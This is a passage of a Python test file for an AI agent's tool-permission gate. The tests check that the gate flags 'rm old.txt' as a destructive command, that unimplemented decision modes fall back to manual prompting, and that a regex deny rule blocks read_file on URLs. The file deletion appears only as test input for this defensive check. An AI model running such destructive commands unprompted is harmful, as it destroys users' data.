    _no_prompt(monkeypatch)
    assert not run_gate("terminal", {"command": "rm old.txt"}).blocked


@pytest.mark.parametrize("mode", ["LLM", "Decision Model"])
def test_unimplemented_modes_fall_back_to_manual(monkeypatch, mode):
    _with_mode(monkeypatch, mode)
    cards = _cards(monkeypatch, "n")
    assert run_gate("terminal", {"command": "rm old.txt"}).blocked
    assert [card[0] for card in cards] == ["Destructive command detected"]


def test_read_file_url_does_not_prompt(monkeypatch):
    _no_prompt(monkeypatch)
    assert not run_gate("read_file", {"path": "https://example.com/shot.png"}).blocked


def test_read_file_url_matches_path_rule_against_raw_url(monkeypatch):
    _no_prompt(monkeypatch)
    ctx = run_gate("read_file", {"path": "https://example.com/shot.png"},
                   Rules(paths={"read_file": [(re.compile(r"^https://"), "deny")]}))
    assert ctx.blocked and ctx.block_reason.startswith("Permission denied:")


if __name__ == "__main__":
    pytest.main([__file__, "-v"])
